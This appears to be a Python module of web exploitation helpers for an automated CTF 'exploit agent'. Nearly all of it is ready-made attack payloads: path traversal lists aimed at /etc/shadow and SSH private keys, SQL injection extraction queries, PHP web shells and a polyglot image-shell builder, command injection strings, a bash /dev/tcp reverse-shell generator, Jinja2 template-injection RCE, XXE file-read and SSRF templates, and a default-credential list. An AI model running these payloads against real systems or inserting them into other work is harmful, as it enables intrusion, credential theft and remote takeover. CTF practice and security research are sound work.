"""
web_attacks.py — web exploitation helpers for common CTF vulnerabilities.
The exploit agent uses these to build targeted attack payloads.
"""

import urllib.parse
from typing import Optional


# ─── LFI / Path Traversal ────────────────────────────────────────────────────

LFI_PAYLOADS = [
    # Basic traversal
    "../../etc/passwd",
    "../../../etc/passwd",
    "../../../../etc/passwd",
    "../../../../../etc/passwd",
    # URL-encoded
    "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "%252e%252e%252fetc%252fpasswd",
    # Null byte (older PHP)
    "../../etc/passwd%00",
    # Wrapper
    "php://filter/convert.base64-encode/resource=/etc/passwd",
    "php://filter/read=convert.base64-encode/resource=../config.php",
    # Interesting Linux files to read
    "/etc/passwd",
    "/etc/shadow",
    "/etc/hosts",
    "/proc/self/environ",
    "/proc/self/cmdline",
    "/var/log/apache2/access.log",
    "/var/log/auth.log",
    "~/.ssh/id_rsa",
    "/root/.ssh/id_rsa",
    "/home/user/.ssh/id_rsa",
]

LFI_TO_RCE_LOG_POISON = (
    "User-Agent: <?php system($_GET['cmd']); ?>"
)


def lfi_wordlist() -> list[str]:
    return LFI_PAYLOADS


# ─── SQL Injection ────────────────────────────────────────────────────────────

SQLI_DETECT = [
    "'",
    "''",
    "1' OR '1'='1",
    "1' OR '1'='1'--",
    "1' OR '1'='1'/*",
    "1 OR 1=1--",
    "' OR 1=1--",
    "admin'--",
    "1; DROP TABLE users--",
]

SQLI_UNION_TEMPLATE = "' UNION SELECT {cols}--"

SQLI_INFO_QUERIES = {
    "mysql_version":   "' UNION SELECT @@version,null,null--",
    "mysql_user":      "' UNION SELECT user(),null,null--",
    "mysql_db":        "' UNION SELECT database(),null,null--",
    "mysql_tables":    "' UNION SELECT table_name,null,null FROM information_schema.tables WHERE table_schema=database()--",
    "mysql_columns":   "' UNION SELECT column_name,null,null FROM information_schema.columns WHERE table_name='{table}'--",
    "postgres_version":"' UNION SELECT version(),null,null--",
    "mssql_version":   "' UNION SELECT @@version,null,null--",
    "sqlite_tables":   "' UNION SELECT name,null FROM sqlite_master WHERE type='table'--",
}


def sqli_payloads() -> list[str]:
    return SQLI_DETECT


def sqlmap_cmd(url: str, param: str, level: int = 3, risk: int = 2, dump: bool = False) -> str:
    cmd = f"sqlmap -u '{url}' -p {param} --level={level} --risk={risk} --batch --random-agent"
    if dump:
        cmd += " --dump"
    return cmd


# ─── File Upload Bypass ───────────────────────────────────────────────────────

UPLOAD_BYPASS_EXTENSIONS = [
    # PHP
    ".php", ".php3", ".php4", ".php5", ".php7", ".phtml", ".phar",
    ".php.jpg", ".php%00.jpg",
    # ASP
    ".asp", ".aspx", ".ashx", ".asmx",
    # JSP
    ".jsp", ".jspx",
    # Double extension
    ".jpg.php", ".png.php",
    # Case
    ".PHP", ".PhP",
]

UPLOAD_MAGIC_BYTES = {
    "jpeg": b"\xff\xd8\xff\xe0",
    "png":  b"\x89PNG\r\n\x1a\n",
    "gif":  b"GIF89a",
    "pdf":  b"%PDF-",
}

WEBSHELL_PHP_SIMPLE = "<?php system($_GET['cmd']); ?>"
WEBSHELL_PHP_FULL = (
    "<?php "
    "if(isset($_REQUEST['cmd'])){"
    "$cmd=$_REQUEST['cmd'];"
    "$output=shell_exec($cmd);"
    "echo '<pre>'.$output.'</pre>';"
    "} ?>"
)


def make_polyglot_webshell(shell: str = WEBSHELL_PHP_SIMPLE) -> bytes:
    """Create a GIF/PHP polyglot — passes image checks, executes as PHP."""
    return b"GIF89a" + shell.encode()


# ─── Command Injection ────────────────────────────────────────────────────────

CMDI_PAYLOADS = [
    "; id",
    "| id",
    "|| id",
    "& id",
    "&& id",
    "`id`",
    "$(id)",
    "; cat /etc/passwd",
    "| cat /etc/passwd",
]


def cmdi_rev_shell(lhost: str, lport: int, separator: str = ";") -> str:
    return f"{separator} bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"


# ─── SSTI (Server-Side Template Injection) ────────────────────────────────────

SSTI_DETECT = [
    "{{7*7}}",         # Jinja2/Twig → 49
    "${7*7}",          # Freemarker/Velocity → 49
    "{{7*'7'}}",       # Jinja2 → 7777777
    "<%= 7*7 %>",      # ERB/Ruby → 49
    "#{7*7}",          # Ruby/Slim → 49
]

SSTI_RCE_JINJA2 = (
    "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}"
)
SSTI_RCE_JINJA2_FULL = (
    "{{% for x in ().__class__.__base__.__subclasses__() %}}"
    "{{% if 'warning' in x.__name__ %}}"
    "{{x()._module.__builtins__['__import__']('os').popen('{cmd}').read()}}"
    "{{% endif %}}{{% endfor %}}"
)


def ssti_payloads() -> list[str]:
    return SSTI_DETECT


# ─── XXE ──────────────────────────────────────────────────────────────────────

XXE_READ_FILE = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>"""

XXE_SSRF = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://{target}/internal">]>
<root>&xxe;</root>"""


# ─── Default Credentials ─────────────────────────────────────────────────────

DEFAULT_CREDS = [
    ("admin", "admin"),
    ("admin", "password"),
    ("admin", "123456"),
    ("admin", "admin123"),
    ("root", "root"),
    ("root", "toor"),
    ("root", "password"),
    ("administrator", "administrator"),
    ("guest", "guest"),
    ("user", "user"),
    ("tomcat", "tomcat"),
    ("tomcat", "s3cret"),
    ("jenkins", "jenkins"),
    ("pi", "raspberry"),
    ("ubuntu", "ubuntu"),
    ("vagrant", "vagrant"),
    ("test", "test"),
]


def default_creds() -> list[tuple]:
    return DEFAULT_CREDS
